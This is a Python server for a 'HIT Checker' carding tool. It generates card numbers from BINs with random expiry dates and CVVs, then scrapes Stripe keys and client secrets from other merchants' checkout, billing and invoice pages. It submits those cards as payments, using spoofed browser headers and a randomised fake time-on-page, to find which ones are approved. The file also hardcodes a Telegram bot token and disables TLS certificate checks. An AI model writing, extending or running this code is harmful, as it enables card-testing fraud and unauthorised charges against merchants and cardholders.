"""
HIT Checker - Local Server
- Login via Telegram OTP (fully local, no remote backend)
- Stripe Checkout / Billing / Invoice hitter (local implementation)
- Card generator (BIN-based with Luhn)
- In-memory saved BINs and hitter history
"""

import http.server
import json
import os
import re
import ssl
import random
import threading
import time
import urllib.request
import urllib.error
from urllib.parse import urlencode

PORT = 5000
STATIC_DIR = os.path.dirname(os.path.abspath(__file__))

# Telegram Bot Token
BOT_TOKEN = "8680374467:AAF0Gva8iJJiTHpn9HdW1Q73LEokeWkgEK8"

# Admin Telegram Chat ID
ADMIN_CHAT_ID = "8766583877"

# SSL context
ssl_ctx = ssl.create_default_context()
ssl_ctx.check_hostname = False
ssl_ctx.verify_mode = ssl.CERT_NONE

# OTP storage: {telegram_id: {"otp": code, "ts": timestamp}}
otp_store = {}

# Current logged-in user
current_session_user = None

OTP_EXPIRY_SECONDS = 300

# In-memory storage
saved_bins = []
hitter_history = []

STRIPE_JS_VERSION = "c740c4cd05"

# ─────────────────────────────────────────
# Telegram helpers
# ─────────────────────────────────────────

def send_telegram_message(chat_id, text, parse_mode=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": chat_id, "text": text}
    if parse_mode:
        payload["parse_mode"] = parse_mode
    req = urllib.request.Request(url, data=json.dumps(payload).encode(), method="POST")
    req.add_header("Content-Type", "application/json")
    try:
        resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=10)
        return json.loads(resp.read().decode()).get("ok", False)
    except Exception as e:
        print(f"  [!] Telegram error: {e}")
        return False


# ─────────────────────────────────────────
# OTP helpers
# ─────────────────────────────────────────

def generate_otp():
    return str(random.randint(100000, 999999))


# ─────────────────────────────────────────
# Card / Luhn helpers
# ─────────────────────────────────────────

def luhn_checksum(number):
    digits = [int(d) for d in str(number)]
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    total = sum(odd_digits)
    for d in even_digits:
        total += sum(divmod(d * 2, 10))
    return total % 10


def luhn_complete(partial):
    """Fill last digit so that Luhn check passes."""
    for d in range(10):
        candidate = partial + str(d)
        if luhn_checksum(candidate) == 0:
            return candidate
    return partial + "0"


def generate_cards(bin_str, amount, month="xx", year="xx", cvv="xxx"):
    """Generate `amount` cards from a BIN using Luhn algorithm."""
    cards = []
    bin_clean = re.sub(r"\D", "", bin_str)
    for _ in range(int(amount)):
        # Fill remaining digits randomly (leave 1 for Luhn)
        needed = 15 - len(bin_clean)
        if needed < 0:
            needed = 0
        random_part = "".join([str(random.randint(0, 9)) for _ in range(needed)])
        partial = bin_clean + random_part
        full_num = luhn_complete(partial)

        # Expiry
        if month == "xx":
            m = str(random.randint(1, 12)).zfill(2)
        else:
            m = month.zfill(2)
        if year == "xx":
            y = str(random.randint(2025, 2029))
        else:
            y = year if len(year) == 4 else "20" + year

        # CVV
        if cvv == "xxx":
            c = "".join([str(random.randint(0, 9)) for _ in range(3)])
        else:
            c = cvv

        cards.append(f"{full_num}|{m}|{y}|{c}")
    return cards


def parse_card(card_str):
    """Parse 'number|mm|yyyy|cvc' into dict."""
    parts = [p.strip() for p in card_str.split("|")]
    if len(parts) < 4:
        return None
    num, month, year, cvc = parts[0], parts[1], parts[2], parts[3]
    if len(year) == 2:
        year = "20" + year
    return {"number": num, "month": month, "year": year, "cvc": cvc}


def masked_card(card_dict):
    n = card_dict["number"]
    masked = n[:6] + "x" * max(0, len(n) - 10) + n[-4:]
    return {"number": masked, "month": card_dict["month"], "year": card_dict["year"]}


# ─────────────────────────────────────────
# Stripe Checkout / Billing / Invoice hitter
# ─────────────────────────────────────────

def _stripe_fetch_page(url):
    """Fetch a Stripe page and return (html, error_dict)."""
    req = urllib.request.Request(url)
    req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")
    req.add_header("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
    try:
        resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=15)
        return resp.read().decode("utf-8", errors="ignore"), None
    except urllib.error.HTTPError as e:
        code = e.code
        if code in (404, 410):
            return None, {"error": "checkout_expired: This session is no longer available."}
        return None, {"error": f"checkout_http_{code}: Could not load checkout page."}
    except Exception as e:
        return None, {"error": f"checkout_fetch_error: {str(e)}"}


def _extract_session_info(html, url):
    """Extract Stripe session details from page HTML."""
    info = {}

    # Publishable key
    m = re.search(r'"publishableKey"\s*:\s*"(pk_(?:live|test)_[^"]+)"', html)
    if not m:
        m = re.search(r'"key"\s*:\s*"(pk_(?:live|test)_[^"]+)"', html)
    if m:
        info["pk"] = m.group(1)

    # Session/intent IDs
    m = re.search(r'(cs_(?:live|test)_[A-Za-z0-9]+)', url + html)
    if m:
        info["session_id"] = m.group(1)

    m = re.search(r'"clientSecret"\s*:\s*"((?:pi|seti)_[^"_]+_secret_[^"]+)"', html)
    if m:
        info["client_secret"] = m.group(1)

    # Merchant / amount / currency
    for key, pattern in [
        ("merchant", r'"(?:businessName|merchantName)"\s*:\s*"([^"]+)"'),
        ("currency", r'"currency"\s*:\s*"([a-z]{3})"'),
        ("success_url", r'"successUrl"\s*:\s*"([^"]+)"'),
        ("customer_email", r'"customerEmail"\s*:\s*"([^"]+)"'),
    ]:
        m = re.search(pattern, html)
        if m:
            info[key] = m.group(1)

    m = re.search(r'"amount"\s*:\s*(\d+)', html)
    if m:
        info["amount"] = int(m.group(1))

    info.setdefault("stripe_js_version", STRIPE_JS_VERSION)
    info.setdefault("billing_required", False)
    return info


def _create_payment_method(card, pk, referer):
    """Create a Stripe PaymentMethod and return (pm_id, error_dict)."""
    payload = urlencode({
        "type": "card",
        "card[number]": card["number"],
        "card[exp_month]": card["month"],
        "card[exp_year]": card["year"],
        "card[cvc]": card["cvc"],
        "key": pk,
        "payment_user_agent": f"stripe.js/{STRIPE_JS_VERSION}; stripe-js-v3/{STRIPE_JS_VERSION}",
        "referrer": referer,
        "time_on_page": str(random.randint(20000, 60000)),
    }).encode()

    req = urllib.request.Request("https://api.stripe.com/v1/payment_methods", data=payload, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    req.add_header("Authorization", f"Bearer {pk}")
    req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
    req.add_header("Origin", "https://js.stripe.com")
    req.add_header("Referer", "https://js.stripe.com/")

    try:
        resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=15)
        body = json.loads(resp.read().decode())
        return body.get("id"), None
    except urllib.error.HTTPError as e:
        try:
            err = json.loads(e.read().decode()).get("error", {})
        except Exception:
            err = {}
        msg = err.get("message", str(e))
        code = err.get("code", "")
        return None, {"declined": f"{code}: {msg}" if code else msg}
    except Exception as e:
        return None, {"error": f"pm_error: {str(e)}"}


def _confirm_payment(pm_id, pk, client_secret, referer):
    """Confirm a PaymentIntent and return (status_str, message_str, error_dict)."""
    if client_secret and "_secret_" in client_secret:
        pi_id = client_secret.split("_secret_")[0]
        payload = urlencode({
            "payment_method": pm_id,
            "expected_payment_method_type": "card",
            "use_stripe_sdk": "true",
            "key": pk,
            "client_secret": client_secret,
        }).encode()
        confirm_url = f"https://api.stripe.com/v1/payment_intents/{pi_id}/confirm"
        req = urllib.request.Request(confirm_url, data=payload, method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        req.add_header("Authorization", f"Bearer {pk}")
        req.add_header("User-Agent", "Mozilla/5.0")
        req.add_header("Referer", referer)
    else:
        payload = urlencode({
            "payment_method": pm_id,
            "key": pk,
        }).encode()
        confirm_url = "https://checkout.stripe.com/api/confirm"
        req = urllib.request.Request(confirm_url, data=payload, method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        req.add_header("User-Agent", "Mozilla/5.0")
        req.add_header("Referer", referer)

    try:
        resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=20)
        body = json.loads(resp.read().decode())
        st = body.get("status", "")
        if st == "succeeded":
            return "approved", "charged: Payment succeeded", None
        elif st in ("requires_action", "requires_source_action"):
            return "approved", f"3ds_required: {st}", None
        else:
            return "declined", f"payment_failed: {st}", None
    except urllib.error.HTTPError as e:
        try:
            err = json.loads(e.read().decode()).get("error", {})
        except Exception:
            err = {}
        msg = err.get("message", str(e))
        code = err.get("code", "")
        decline_code = err.get("decline_code", "")
        label = decline_code or code
        full_msg = f"{label}: {msg}" if label else msg
        if "checkout_not_active" in code or "session" in msg.lower():
            return None, None, {"error": f"checkout_not_active_session: {msg}"}
        return "declined", full_msg, None
    except Exception as e:
        return None, None, {"error": f"confirm_error: {str(e)}"}


def hit_stripe(url_key, url_value, card_str, session_cache):
    """
    Generic Stripe hitter.
    url_key: 'checkoutUrl' | 'billingUrl' | 'invoiceUrl'
    """
    start = time.time()
    card = parse_card(card_str)
    if not card:
        return {"error": "invalid_card_format: Use number|mm|yy|cvc"}

    info = dict(session_cache) if session_cache else {}

    # Fetch page if no PK yet
    if not info.get("pk"):
        html, err = _stripe_fetch_page(url_value)
        if err:
            return err
        extracted = _extract_session_info(html, url_value)
        info.update({k: v for k, v in extracted.items() if v is not None})

    pk = info.get("pk")
    if not pk:
        return {"error": "checkout_no_pk: Could not extract publishable key from page."}

    # Build the session_cache for response
    new_cache = {
        "pk": pk,
        "session_id": info.get("session_id"),
        "client_secret": info.get("client_secret"),
        "merchant": info.get("merchant"),
        "amount": info.get("amount"),
        "currency": info.get("currency"),
        "success_url": info.get("success_url", ""),
        "stripe_js_version": STRIPE_JS_VERSION,
        "billing_required": info.get("billing_required", False),
        "customer_email": info.get("customer_email"),
    }

    # Create payment method
    pm_id, pm_err = _create_payment_method(card, pk, url_value)
    elapsed = round(time.time() - start, 2)
    card_info = masked_card(card)

    if pm_err:
        if "declined" in pm_err:
            return {"status": "declined", "message": pm_err["declined"], "card_info": card_info, "elapsed": elapsed, "session_cache": new_cache}
        return {"error": pm_err.get("error", "pm_error")}

    # Confirm payment
    status, message, conf_err = _confirm_payment(pm_id, pk, info.get("client_secret"), url_value)
    elapsed = round(time.time() - start, 2)

    if conf_err:
        return conf_err

    return {"status": status, "message": message, "card_info": card_info, "elapsed": elapsed, "session_cache": new_cache}


# ─────────────────────────────────────────
# Local file serving
# ─────────────────────────────────────────

def serve_local_api(handler, path):
    local_file = os.path.join(STATIC_DIR, path.lstrip("/") + ".html")
    if os.path.isfile(local_file):
        with open(local_file, "r", encoding="utf-8") as f:
            content = f.read()
        body = content.encode()
        handler.send_response(200)
        handler.send_header("Content-Type", "application/json")
        handler.send_header("Content-Length", str(len(body)))
        handler.end_headers()
        handler.wfile.write(body)
        return True
    return False


# ─────────────────────────────────────────
# HTTP Handler
# ─────────────────────────────────────────

class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=STATIC_DIR, **kwargs)

    def log_message(self, format, *args):
        pass  # suppress default access log

    def _send_json(self, data, status=200):
        body = json.dumps(data).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _read_body(self):
        length = self.headers.get("Content-Length")
        if length:
            raw = self.rfile.read(int(length))
            try:
                return json.loads(raw.decode())
            except Exception:
                return {}
        return {}

    def _handle_api(self, method):
        global current_session_user
        path = self.path.split("?")[0]

        # ── Auth: session ──────────────────────────────────
        if path == "/api/auth/session":
            if current_session_user:
                self._send_json({"authenticated": True, "user": current_session_user})
            else:
                self._send_json({"authenticated": False})
            return

        if path == "/api/auth/logout" and method == "POST":
            current_session_user = None
            self._send_json({"success": True})
            return

        if path == "/api/auth/request-otp" and method == "POST":
            body = self._read_body()
            user_id = str(body.get("userId", "")).strip()
            if not user_id:
                self._send_json({"success": False, "message": "userId required"}, 400)
                return
            current_session_user = None
            otp = generate_otp()
            otp_store[user_id] = {"otp": otp, "ts": time.time()}
            print(f"  [OTP] Generated for {user_id}: {otp}")
            msg = f"🔐 Your HIT Checker OTP:\n\n`{otp}`\n\n⏳ Valid for 5 minutes."
            sent = send_telegram_message(user_id, msg, parse_mode="Markdown")
            if sent:
                self._send_json({"success": True, "message": "OTP sent to your Telegram"})
            else:
                self._send_json({"success": False, "message": "Could not send OTP. Start the bot first."}, 400)
            return

        if path == "/api/auth/verify-otp" and method == "POST":
            body = self._read_body()
            user_id = str(body.get("userId", "")).strip()
            otp_input = str(body.get("otp", "")).strip()
            if not user_id or not otp_input:
                self._send_json({"success": False, "message": "userId and otp required"}, 400)
                return
            stored = otp_store.get(user_id)
            if not stored:
                self._send_json({"success": False, "message": "No OTP found. Request a new one."}, 401)
                return
            if time.time() - stored["ts"] > OTP_EXPIRY_SECONDS:
                del otp_store[user_id]
                self._send_json({"success": False, "message": "OTP expired. Request a new one."}, 401)
                return
            if otp_input != stored["otp"]:
                self._send_json({"success": False, "message": "Invalid OTP. Try again."}, 401)
                return
            del otp_store[user_id]
            current_session_user = {
                "telegramId": user_id,
                "id": user_id,
                "firstName": "Member",
                "plan": "Premium",
                "membership": "Premium",
            }
            print(f"  [AUTH] Login success for Telegram ID: {user_id}")
            try:
                admin_msg = (
                    f"✅ New Login Alert\n\n"
                    f"Telegram ID: `{user_id}`\n"
                    f"Time: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}"
                )
                send_telegram_message(ADMIN_CHAT_ID, admin_msg, parse_mode="Markdown")
            except Exception:
                pass
            self._send_json({"success": True, "user": current_session_user})
            return

        # ── Hitter: Stripe Checkout ────────────────────────
        if path == "/api/tools/stripe-co" and method == "POST":
            body = self._read_body()
            result = hit_stripe("checkoutUrl", body.get("checkoutUrl", ""), body.get("card", ""), body.get("sessionCache"))
            print(f"  [HIT-CO] {body.get('card','')[:16]} → {result.get('status', result.get('error', '?'))}: {result.get('message','')[:60]}")
            self._send_json(result)
            return

        # ── Hitter: Stripe Billing ─────────────────────────
        if path == "/api/tools/stripe-billing" and method == "POST":
            body = self._read_body()
            result = hit_stripe("billingUrl", body.get("billingUrl", ""), body.get("card", ""), body.get("sessionCache"))
            print(f"  [HIT-BILLING] {body.get('card','')[:16]} → {result.get('status', result.get('error', '?'))}: {result.get('message','')[:60]}")
            self._send_json(result)
            return

        # ── Hitter: Stripe Invoice ─────────────────────────
        if path == "/api/tools/stripe-invoice" and method == "POST":
            body = self._read_body()
            result = hit_stripe("invoiceUrl", body.get("invoiceUrl", ""), body.get("card", ""), body.get("sessionCache"))
            print(f"  [HIT-INV] {body.get('card','')[:16]} → {result.get('status', result.get('error', '?'))}: {result.get('message','')[:60]}")
            self._send_json(result)
            return

        # ── Card Generator ─────────────────────────────────
        if path == "/api/tools/generate" and method == "POST":
            body = self._read_body()
            bin_str = str(body.get("bin", "")).strip()
            amount = min(int(body.get("amount", 10)), 50)
            month = str(body.get("month", "xx"))
            year = str(body.get("year", "xx"))
            cvv = str(body.get("cvv", "xxx"))
            if not bin_str:
                self._send_json({"error": "bin required"}, 400)
                return
            cards = generate_cards(bin_str, amount, month, year, cvv)
            self._send_json({"cards": cards, "bin": bin_str, "amount": len(cards)})
            return

        # ── Saved BINs ─────────────────────────────────────
        if path == "/api/tools/saved-bins":
            if method == "GET":
                self._send_json({"bins": saved_bins})
                return
            if method == "POST":
                body = self._read_body()
                b = body.get("bin", "").strip()
                label = body.get("label", b[:6])
                if b and not any(x["bin"] == b for x in saved_bins):
                    saved_bins.append({"bin": b, "label": label})
                self._send_json({"bins": saved_bins})
                return
            if method == "DELETE":
                body = self._read_body()
                b = body.get("bin", "").strip()
                saved_bins[:] = [x for x in saved_bins if x["bin"] != b]
                self._send_json({"bins": saved_bins})
                return

        # ── Hitter History ─────────────────────────────────
        if path == "/api/tools/hitter-history":
            if method == "GET":
                self._send_json({"sessions": hitter_history})
                return
            if method == "POST":
                body = self._read_body()
                hitter_history.insert(0, body)
                if len(hitter_history) > 50:
                    hitter_history.pop()
                self._send_json({"success": True})
                return

        # ── All other GET: serve local files ───────────────
        if method == "GET":
            if serve_local_api(self, path):
                return

        self._send_json({"error": "Not found"}, 404)

    def do_GET(self):
        if self.path.startswith("/api/"):
            self._handle_api("GET")
        else:
            path = self.path.split("?")[0]
            file_path = os.path.join(STATIC_DIR, path.lstrip("/"))
            if os.path.isfile(file_path) or path == "/":
                super().do_GET()
            else:
                self.path = "/autohitter.html"
                super().do_GET()

    def do_POST(self):
        if self.path.startswith("/api/"):
            self._handle_api("POST")
        else:
            self.send_error(405)

    def do_PUT(self):
        if self.path.startswith("/api/"):
            self._handle_api("PUT")
        else:
            self.send_error(405)

    def do_DELETE(self):
        if self.path.startswith("/api/"):
            self._handle_api("DELETE")
        else:
            self.send_error(405)

    def do_PATCH(self):
        if self.path.startswith("/api/"):
            self._handle_api("PATCH")
        else:
            self.send_error(405)


# ─────────────────────────────────────────
# Bot polling
# ─────────────────────────────────────────

if __name__ == "__main__":

    def bot_polling():
        bot_api = f"https://api.telegram.org/bot{BOT_TOKEN}"
        offset = 0
        try:
            req = urllib.request.Request(f"{bot_api}/getUpdates?offset=-1&timeout=0")
            resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=10)
            data = json.loads(resp.read().decode())
            if data.get("ok") and data.get("result"):
                offset = data["result"][-1]["update_id"] + 1
        except Exception:
            pass

        print("  [BOT] Polling started")

        while True:
            try:
                req = urllib.request.Request(f"{bot_api}/getUpdates?offset={offset}&timeout=30")
                resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=35)
                data = json.loads(resp.read().decode())
                if data.get("ok"):
                    for update in data.get("result", []):
                        offset = update["update_id"] + 1
                        msg = update.get("message", {})
                        text = msg.get("text", "")
                        chat = msg.get("chat", {})
                        chat_id = chat.get("id")
                        first_name = chat.get("first_name", "User")
                        if not chat_id:
                            continue
                        if text == "/start":
                            reply = (
                                f"Welcome to HIT Checker Bot, {first_name}!\n\n"
                                f"Your Telegram Chat ID:\n`{chat_id}`\n\n"
                                f"Tap the ID above to copy it,\nthen paste it on the login page."
                            )
                            send_telegram_message(chat_id, reply, parse_mode="Markdown")
                            print(f"  [BOT] /start from {first_name} ({chat_id})")
            except Exception:
                time.sleep(3)

    def update_bot_username():
        try:
            req = urllib.request.Request(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe")
            resp = urllib.request.urlopen(req, context=ssl_ctx, timeout=10)
            data = json.loads(resp.read().decode())
            if data.get("ok"):
                uname = data["result"].get("username", "autohittrobot")
                bot_file = os.path.join(STATIC_DIR, "api", "bot", "username.html")
                os.makedirs(os.path.dirname(bot_file), exist_ok=True)
                with open(bot_file, "w", encoding="utf-8") as f:
                    json.dump({"username": uname}, f)
                print(f"  [BOT] Username: @{uname}")
        except Exception as e:
            print(f"  [BOT] Could not fetch bot info: {e}")

    server = http.server.HTTPServer(("0.0.0.0", PORT), Handler)
    print(f"[*] HIT Checker running at http://127.0.0.1:{PORT}/autohitter.html")

    def start_bot():
        update_bot_username()
        bot_polling()

    threading.Thread(target=start_bot, daemon=True).start()

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nServer stopped.")
        server.server_close()
